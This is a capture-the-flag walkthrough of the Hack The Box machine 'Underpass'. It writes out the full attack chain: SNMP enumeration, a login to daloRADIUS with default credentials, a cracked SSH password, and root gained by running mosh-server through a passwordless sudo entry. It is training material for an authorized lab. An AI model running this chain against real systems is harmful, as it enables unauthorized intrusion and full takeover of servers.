# Hack The Box – Underpass | Linux Easy
![](images/3.png)
## Introduction

Underpass is an easy-level Linux machine on Hack The Box. The initial enumeration reveals SSH and HTTP services, but further investigation through SNMP uncovers important information about the target.

Using the information gathered from SNMP, we identify a daloRADIUS management interface and discover that it is accessible using default credentials. This allows us to retrieve a user's password hash, crack it, and obtain SSH access.

For privilege escalation, we discover that the compromised user can execute the Mosh server binary as root without entering a password. By starting a privileged Mosh session and connecting to it from our attacking machine, we obtain a root shell.

## Machine Information

| Property | Details |
|---|---|
| Machine | Underpass |
| Platform | Hack The Box |
| Target IP | 10.10.11.83 |
| Attacker IP | 10.10.14.25 |
| Operating System | Linux |
| Difficulty | Easy |

## 1. Reconnaissance

### Initial Port Scan

I started by performing an Nmap scan to identify the services exposed by the target.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ nmap -sS -sV -sC -oN underpass_scan.txt 10.10.11.83
```

The scan identified two open TCP ports:

| Port | Service | Version |
|---|---|---|
| 22/tcp | SSH | OpenSSH 8.9p1 |
| 80/tcp | HTTP | Apache 2.4.52 |

The web server displays the default Apache Ubuntu page. A directory enumeration attempt does not reveal anything particularly useful, so I decided to investigate other network services.

### UDP Enumeration

Since the TCP scan did not expose an obvious entry point, I performed a UDP scan against the most common ports.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ sudo nmap -sU -sV --top-ports=10 10.10.11.83
```

The interesting result was:

```text
PORT    STATE SERVICE VERSION
161/udp open  snmp    SNMPv1 server; net-snmp SNMPv3 server
```

SNMP is running on UDP port 161.

The service information also revealed an interesting hostname:

```text
UnDerPass.htb is the only daloradius server in the basin!
```

This provides our first clue about the software running on the target.

## 2. SNMP Enumeration

SNMP (Simple Network Management Protocol) is commonly used to monitor and manage network devices. If improperly configured, it can expose sensitive information about the underlying system.

In this case, the SNMP service responds to requests using the community string `public`.

I used `snmpbulkwalk` to enumerate the available OIDs and retrieve information from the target.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ snmpbulkwalk -c public -v2c 10.10.11.83 .
```

The output revealed several interesting details.

The most useful findings were:

1. An email address: `steve@underpass.htb`
2. A hexadecimal timestamp-like value: `07E90509163303002B0000`
3. A hostname description referencing daloRADIUS.
![](images/0.png)
The hostname reference suggests that the target may be running daloRADIUS, a web-based RADIUS management application.
![](images/1.png)

This gives us a new direction for web enumeration.

## 3. Initial Foothold

### Discovering the daloRADIUS Interface

I researched the daloRADIUS application and reviewed its publicly available source code to identify the operator login interface.

The management interface is accessible through:

```text
http://10.10.11.83/daloradius/app/operators/login.php
```

The main web page did not expose this interface directly, but knowing the application's directory structure helped identify the correct location.

I also checked the publicly documented default credentials.

The operator login accepts:

```text
Username: administrator
Password: radius
```

Using these credentials, I was able to access the daloRADIUS management panel.

### Enumerating Registered Users

After logging in, I explored the available user-management functionality.

The application contained a user named:

```text
svcMosh
```

Along with the username, the interface exposed a password hash.

This was an important discovery because it provided a potential route to authenticate directly to the Linux machine.

### Cracking the Password Hash
![](images/2.png)
I copied the retrieved hash and attempted to recover its plaintext value using a password-cracking tool.

Hashcat or John the Ripper can be used for this task, depending on the hash format.

After successfully cracking the hash, I recovered the following credentials:

```text
Username: svcMosh
Password: underwaterfriends
```

We now have valid credentials for a potential SSH login.

## 4. SSH Access – User Shell

Since port 22 is open, I attempted to authenticate using the recovered credentials.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ ssh svcMosh@10.10.11.83
```

Enter the recovered password when prompted:

```text
underwaterfriends
```

Authentication succeeds, giving us an interactive shell on the target.

**Target Machine:**

```bash
svcMosh@underpass:~$ whoami
svcMosh

svcMosh@underpass:~$ id
```

We have successfully gained access as the `svcMosh` user.

## 5. Privilege Escalation

### Checking Sudo Permissions

After obtaining the initial shell, I checked the user's sudo privileges to identify commands that could be executed with elevated permissions.

**Target Machine:**

```bash
svcMosh@underpass:~$ sudo -l
```

The output revealed:

```text
Matching Defaults entries for svcMosh on localhost:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin,
    use_pty

User svcMosh may run the following commands on localhost:
    (ALL) NOPASSWD: /usr/bin/mosh-server
```

The important entry is:

```text
(ALL) NOPASSWD: /usr/bin/mosh-server
```

This means that `svcMosh` can execute the Mosh server binary as any user, including root, without providing a sudo password.

### Understanding Mosh

Mosh (Mobile Shell) is an alternative to SSH designed for interactive remote terminal sessions.

Unlike a traditional SSH session, Mosh uses UDP for communication after the initial connection setup.

Its server component, `mosh-server`, creates a terminal session and provides connection details, including a session key.

Since we can execute this server binary with root privileges, we can use it to establish a privileged terminal session.

### Installing Mosh on the Attacker Machine

First, make sure Mosh is installed on the attacking machine.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ sudo apt update
iamwhoiam@stp369:~$ sudo apt install mosh -y
```

### Starting the Mosh Server as Root

Back on the target, execute the Mosh server using sudo.

**Target Machine:**

```bash
svcMosh@underpass:~$ sudo /usr/bin/mosh-server new -p 61337
```

The server will display connection information similar to:

```text
MOSH CONNECT 61337 <SESSION_KEY>
```

It will also display additional session information.

The important values are:

- UDP port: `61337`
- Session key: The value printed after `MOSH CONNECT`

Since the Mosh server was started through sudo, the session runs with root privileges.

### Connecting to the Privileged Session

Return to the attacking machine and use the `mosh-client` binary to connect to the target.

Set the session key returned by the server in the `MOSH_KEY` environment variable.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ MOSH_KEY=<SESSION_KEY> mosh-client 10.10.11.83 61337
```

Replace `<SESSION_KEY>` with the actual key displayed by `mosh-server`.

Make sure UDP port 61337 is reachable through the HTB VPN connection.

If the connection succeeds, an interactive terminal session opens with root privileges.

### Confirming Root Access

Run the following commands in the new session:

```bash
root@underpass:~# whoami
root

root@underpass:~# id
```

We have successfully escalated our privileges to root.

![](images/4.png)
## 6. Conclusion

Underpass demonstrates how information disclosure through SNMP can lead to an initial compromise and how an incorrectly configured sudo permission can result in complete system access.

The initial foothold involved enumerating SNMP to discover information about the daloRADIUS application. Default operator credentials provided access to the management interface, where we recovered and cracked the password hash belonging to `svcMosh`.

Using the recovered password, we established an SSH session.

For the final stage, we identified that the user could execute `/usr/bin/mosh-server` as root without a password. Starting a privileged Mosh session and connecting through `mosh-client` provided a root shell.

### Key Takeaways

1. **SNMP Enumeration:** Misconfigured SNMP services can expose useful system information and application details.
2. **Default Credentials:** Applications should never retain default administrative credentials in production environments.
3. **Password Security:** Password hashes should be stored using secure password-hashing algorithms.
4. **Sudo Misconfiguration:** Allowing users to execute powerful binaries as root can create privilege escalation opportunities.
5. **Mosh:** Understanding how remote terminal services operate can help identify security weaknesses in their configurations.

**Final Result: UNDERPASS – PWNED!**

*Disclaimer: This walkthrough is intended for educational purposes and authorized Hack The Box environments only.*
